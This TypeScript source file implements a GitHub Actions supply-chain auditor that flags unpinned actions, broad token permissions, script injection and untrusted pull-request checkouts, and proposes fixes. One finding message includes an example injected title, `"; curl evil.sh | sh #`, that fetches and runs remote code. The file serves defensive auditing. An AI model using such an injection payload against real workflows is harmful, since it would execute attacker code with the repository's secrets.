import path from 'node:path';
import { repoGlob } from '../utils/repoFiles';
import { parse } from 'yaml';
import { fileExists, parseJsonSafe, readFileSafe } from '../utils/security';
import { issue } from './issue';
import { auditExposure } from './workflowExposure';
import type { ConfigIssue, QuickFix, WorkflowReport } from '../types';

// GitHub Actions supply-chain checks modelled on OpenSSF Scorecard's Dangerous-Workflow,
// Token-Permissions, Pinned-Dependencies, and Dependency-Update-Tool checks.

/** Event fields an outside contributor controls (GitHub Security Lab's list). */
const UNTRUSTED_EXPR_RE = /\$\{\{[^}]*?\b(github\.event\.(?:issue\.(?:title|body)|pull_request\.(?:title|body|head\.(?:ref|label|repo\.default_branch))|comment\.body|review\.body|review_comment\.body|discussion\.(?:title|body)|pages\.[^}]*?\.page_name|commits\.[^}]*?\.(?:message|author\.(?:email|name))|head_commit\.(?:message|author\.(?:email|name))|workflow_run\.(?:head_branch|head_commit\.message|display_title))|github\.head_ref)\b[^}]*\}\}/;
/** A checkout of the pull request's own code. */
const PR_HEAD_REF_RE = /github\.event\.(?:pull_request\.head\.(?:sha|ref)|workflow_run\.head_(?:sha|branch))|github\.head_ref|refs\/pull\//;
const SHA_RE = /^[0-9a-f]{40}$/i;
const TRUSTED_OWNERS = new Set(['actions', 'github']);
const RENOVATE_FILES = ['renovate.json', 'renovate.json5', '.renovaterc', '.renovaterc.json', '.github/renovate.json', '.github/renovate.json5', '.gitlab/renovate.json'];

type Yaml = Record<string, unknown>;
interface Step { uses?: unknown; run?: unknown; with?: unknown; name?: unknown }
interface Job { steps?: unknown; permissions?: unknown; uses?: unknown; environment?: unknown; if?: unknown }

const asObject = (v: unknown): Yaml => (v && typeof v === 'object' && !Array.isArray(v) ? v as Yaml : {});

function triggers(on: unknown): string[] {
  if (typeof on === 'string') return [on];
  if (Array.isArray(on)) return on.filter((t): t is string => typeof t === 'string');
  return Object.keys(asObject(on));
}

/** 1-based line of the first line matching `re`, for precise annotations. */
function lineOf(content: string, re: RegExp): number | undefined {
  const idx = content.split('\n').findIndex((l) => re.test(l));
  return idx >= 0 ? idx + 1 : undefined;
}

/** Shell commands that look up the commit each unpinned action reference points at. */
function pinCommands(refs: string[]): QuickFix {
  const lines = [...new Set(refs)].slice(0, 8).map((ref) => {
    const [repo, tag] = ref.split('@');
    const slug = repo.split('/').slice(0, 2).join('/');
    return `gh api repos/${slug}/commits/${tag} --jq .sha   # then: uses: ${repo}@<sha> # ${tag}`;
  });
  return { label: 'Look up each commit SHA', language: 'bash', content: lines.join('\n') };
}

/** A dependabot.yml covering the ecosystems this repository actually uses. */
async function dependabotFile(repoPath: string): Promise<QuickFix> {
  const found = await repoGlob(['**/package.json', '**/requirements*.txt', '**/pyproject.toml', '**/go.mod', '**/Cargo.toml', '**/Gemfile', '**/composer.json', '**/Dockerfile'],
    { cwd: repoPath, ignore: ['**/node_modules/**', '**/.git/**', '**/dist/**', '**/vendor/**', '**/{fixtures,examples,test,tests}/**'], deep: 3, suppressErrors: true });
  const ecosystem = (f: string): string => (f.endsWith('package.json') ? 'npm' : /requirements|pyproject/.test(f) ? 'pip' : f.endsWith('go.mod') ? 'gomod'
    : f.endsWith('Cargo.toml') ? 'cargo' : f.endsWith('Gemfile') ? 'bundler' : f.endsWith('composer.json') ? 'composer' : 'docker');
  const byEcosystem = new Map<string, Set<string>>();
  for (const f of found) {
    const dir = `/${path.posix.dirname(f) === '.' ? '' : path.posix.dirname(f)}`;
    byEcosystem.set(ecosystem(f), new Set([...(byEcosystem.get(ecosystem(f)) ?? []), dir]));
  }
  const entries = [...byEcosystem].map(([eco, dirs]) => {
    const list = [...dirs].sort();
    return `  - package-ecosystem: ${eco}\n    ${list.length === 1 ? `directory: "${list[0]}"` : `directories: [${list.map((d) => `"${d}"`).join(', ')}]`}\n    schedule:\n      interval: weekly`;
  });
  entries.push('  - package-ecosystem: github-actions\n    directory: "/"\n    schedule:\n      interval: weekly');
  return { label: 'Add this file', language: 'yaml', path: '.github/dependabot.yml', content: `version: 2\nupdates:\n${entries.join('\n\n')}` };
}

export interface WorkflowAnalysis {
  report: WorkflowReport;
  issues: ConfigIssue[];
}

/** Audit every GitHub Actions workflow in the repository. */
export async function analyzeWorkflows(repoPath: string, hasDependencies: boolean): Promise<WorkflowAnalysis> {
  const workflows = (await repoGlob('.github/workflows/*.{yml,yaml}', { cwd: repoPath, dot: true, suppressErrors: true })).sort();
  const issues: ConfigIssue[] = [];
  const unpinned: Array<{ file: string; ref: string; mutableBranch: boolean; line?: number }> = [];
  const noPermissions: string[] = [];
  let thirdParty = 0;
  let pinned = 0;
  let withPermissions = 0;

  for (const file of workflows) {
    const content = readFileSafe(path.join(repoPath, file), 500_000);
    if (!content) continue;
    let doc: Yaml;
    try {
      doc = asObject(parse(content));
    } catch {
      continue; // invalid YAML is GitHub's error to report; nothing reliable to check
    }
    const on = triggers(doc.on ?? doc[true as unknown as string]);
    const privileged = on.filter((t) => t === 'pull_request_target' || t === 'workflow_run');
    const jobs = Object.values(asObject(doc.jobs)).map((j) => asObject(j) as Job);
    issues.push(...auditExposure(file, content, doc, on));
    // From a fork, `pull_request` runs with a read-only token and no secrets, so injected code gains little
    const onlyPullRequest = on.length > 0 && on.every((t) => t === 'pull_request' || t === 'push' || t === 'workflow_dispatch') && on.includes('pull_request');

    // ── Token permissions ─────────────────────────────────────────────────
    const topPermissions = doc.permissions;
    if (topPermissions !== undefined) withPermissions++;
    const writeAll = [topPermissions, ...jobs.map((j) => j.permissions)].some((p) => p === 'write-all');
    if (writeAll) {
      issues.push(issue(
        'high', 0.85, 'supply_chain',
        `Workflow grants \`write-all\` token permissions: ${file}`,
        `\`${file}\` gives its GITHUB_TOKEN write access to every scope. Any compromised step or dependency can push code, publish releases, or edit issues.`,
        'Replace `write-all` with the narrowest scopes the job needs, e.g. `permissions: { contents: read }`.',
        { filePath: file, line: lineOf(content, /write-all/), evidence: [`${file}: permissions: write-all`] },
      ));
    } else if (topPermissions === undefined && jobs.some((j) => j.permissions === undefined && j.uses === undefined)) {
      noPermissions.push(file);
    }

    for (const job of jobs) {
      const steps = Array.isArray(job.steps) ? job.steps.map((s) => asObject(s) as Step) : [];
      for (const step of steps) {
        // ── Pinned actions ────────────────────────────────────────────────
        if (typeof step.uses === 'string' && !step.uses.startsWith('./')) {
          const [repo, ref = ''] = step.uses.replace(/^docker:\/\//, '').split('@');
          const owner = repo.split('/')[0];
          if (!step.uses.startsWith('docker://') && !TRUSTED_OWNERS.has(owner)) {
            thirdParty++;
            if (SHA_RE.test(ref)) pinned++;
            else unpinned.push({ file, ref: step.uses, mutableBranch: /^(?:main|master|dev|develop|latest|HEAD)$/.test(ref), line: lineOf(content, new RegExp(step.uses.replace(/[.*+?^${}()|[\]\\]/g, '\\$&'))) });
          }
        }

        // ── Script injection ──────────────────────────────────────────────
        const script = typeof step.run === 'string' ? step.run
          : typeof step.uses === 'string' && step.uses.startsWith('actions/github-script') ? String(asObject(step.with).script ?? '') : '';
        const injected = script.match(UNTRUSTED_EXPR_RE);
        if (injected) {
          issues.push(issue(
            onlyPullRequest ? 'medium' : 'high', 0.8, 'security',
            `Script injection: \`${injected[1]}\` is expanded inside a script in ${file}`,
            `A \`run:\` script in \`${file}\` interpolates \`${injected[1]}\`, which anyone opening an issue or pull request controls. A title like \`"; curl evil.sh | sh #\` runs as code ${onlyPullRequest ? 'in this workflow. Pull requests from forks get a read-only token and no secrets, which limits the damage, but not for branches in this repository' : 'with the workflow\'s token and secrets'}.`,
            `Pass the value through an environment variable instead: \`env: { VALUE: \${{ ${injected[1]} }} }\` and use \`"$VALUE"\` in the script.`,
            { filePath: file, line: lineOf(content, new RegExp(injected[1].replace(/[.*+?^${}()|[\]\\]/g, '\\$&'))), evidence: [`${file}: \${{ ${injected[1]} }} inside run:`],
              fix: { label: 'Pass it through env', language: 'yaml', path: file, content: `- name: ${String(step.name ?? 'Use the value safely')}\n  env:\n    UNTRUSTED: \${{ ${injected[1]} }}\n  run: |\n    echo "$UNTRUSTED"   # quoted shell variable, never re-parsed as code` } },
          ));
        }

        // ── Untrusted checkout in a privileged workflow ("pwn request") ──
        if (privileged.length > 0 && typeof step.uses === 'string' && /^actions\/checkout@/.test(step.uses)) {
          const ref = String(asObject(step.with).ref ?? '');
          if (PR_HEAD_REF_RE.test(ref)) {
            // An environment can require a maintainer's approval, and a label or association check filters who gets in
            const gate = job.environment !== undefined ? 'an `environment`' : /author_association|\.labels|\.login\s*==/.test(String(job.if ?? '')) ? 'an `if:` condition' : null;
            issues.push(issue(
              gate ? 'high' : 'critical', gate ? 0.5 : 0.85, 'security',
              `\`${privileged[0]}\` workflow checks out untrusted pull request code: ${file}`,
              `\`${file}\` runs on \`${privileged[0]}\`, which has secrets and a write token, and then checks out the pull request's head. Any fork can open a PR whose build scripts steal those secrets.`,
              'Use the `pull_request` trigger for building PR code, or split the job: build untrusted code without secrets, then act on its artifacts in a separate privileged workflow.',
              { filePath: file, line: lineOf(content, /ref:\s*.*(?:head|refs\/pull)/), evidence: [`on: ${privileged.join(', ')}`, `actions/checkout ref: ${ref}`],
                whyDoctorDevBelievesThis: 'This is the "pwn request" pattern behind several real-world supply-chain compromises.',
                whyUncertain: gate ? `The job is guarded by ${gate}, which may already require a maintainer's approval. It is also safe if the checked-out code is only read, never run.` : undefined },
            ));
          }
        }
      }
    }
  }

  if (noPermissions.length > 0) {
    issues.push(issue(
      'low', 0.5, 'supply_chain',
      `${noPermissions.length} workflow(s) do not declare token permissions`,
      `Without a \`permissions:\` block the GITHUB_TOKEN gets the repository's default scopes, which are read-write on older repositories and organizations.`,
      'Add `permissions: { contents: read }` at the top of each workflow and widen it per job only where needed.',
      { filePath: noPermissions[0], affectedFiles: noPermissions, evidence: noPermissions.map((f) => `${f}: no top-level permissions`),
        fix: { label: 'Add near the top of each workflow', language: 'yaml', content: 'permissions:\n  contents: read' },
        whyUncertain: 'Repositories created after February 2023 default to a read-only token.' },
    ));
  }

  const branchRefs = unpinned.filter((u) => u.mutableBranch);
  if (branchRefs.length > 0) {
    issues.push(issue(
      'medium', 0.75, 'supply_chain',
      `${branchRefs.length} third-party action(s) run from a moving branch`,
      `${branchRefs.slice(0, 3).map((u) => `\`${u.ref}\``).join(', ')} follow${branchRefs.length === 1 ? 's' : ''} a branch, so whatever its owner pushes next runs in your CI with your secrets.`,
      'Pin each action to a full commit SHA (with the version in a comment), and let Dependabot or Renovate bump it.',
      { filePath: branchRefs[0].file, line: branchRefs[0].line, affectedFiles: [...new Set(branchRefs.map((u) => u.file))], evidence: branchRefs.slice(0, 8).map((u) => `${u.file}: ${u.ref}`),
        fix: pinCommands(branchRefs.map((u) => u.ref)) },
    ));
  }
  const tagRefs = unpinned.filter((u) => !u.mutableBranch);
  if (tagRefs.length > 0) {
    issues.push(issue(
      'low', 0.6, 'supply_chain',
      `${tagRefs.length} third-party action(s) are not pinned to a commit SHA`,
      `Tags such as \`${tagRefs[0].ref}\` can be moved to point at different code, as in the 2025 tj-actions/changed-files compromise.`,
      'Pin third-party actions to a full commit SHA, e.g. `uses: owner/action@<40-char sha> # v4.1.0`.',
      { filePath: tagRefs[0].file, line: tagRefs[0].line, affectedFiles: [...new Set(tagRefs.map((u) => u.file))], evidence: tagRefs.slice(0, 8).map((u) => `${u.file}: ${u.ref}`),
        fix: pinCommands(tagRefs.map((u) => u.ref)) },
    ));
  }

  const pkg = parseJsonSafe<Record<string, unknown>>(readFileSafe(path.join(repoPath, 'package.json')) ?? '');
  const hasUpdateTool = ['.github/dependabot.yml', '.github/dependabot.yaml', ...RENOVATE_FILES].some((f) => fileExists(path.join(repoPath, f)))
    || Boolean(pkg && 'renovate' in pkg);
  if (!hasUpdateTool && hasDependencies && workflows.length > 0) {
    issues.push(issue(
      'info', 0.9, 'supply_chain',
      'No automated dependency updates',
      'Neither Dependabot nor Renovate is configured, so security fixes in dependencies and pinned actions arrive only when someone remembers to update.',
      'Add `.github/dependabot.yml` with `npm` (or your ecosystem) and `github-actions` update entries.',
      { evidence: ['No .github/dependabot.yml or Renovate config found'], fix: await dependabotFile(repoPath) },
    ));
  }

  return {
    report: { workflows, thirdPartyActions: thirdParty, pinnedActions: pinned, workflowsWithPermissions: withPermissions, hasDependencyUpdateTool: hasUpdateTool },
    issues,
  };
}
